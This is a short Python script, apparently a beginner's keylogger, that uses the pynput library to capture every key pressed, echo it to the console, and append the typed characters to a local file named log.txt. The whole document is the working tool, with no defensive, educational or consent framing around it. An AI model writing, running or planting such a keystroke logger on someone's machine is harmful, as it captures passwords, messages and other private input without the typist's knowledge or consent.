from pynput import keyboard

def keyPressed(key):
    print(str(key))
    with open("log.txt", "a") as log:
        try:
            char = key.char
            log.write(char)
        except:
            print("Error unable to log key")

if __name__ == "__main__":
    listener = keyboard.Listener(on_press=keyPressed)
    listener.start()
    input()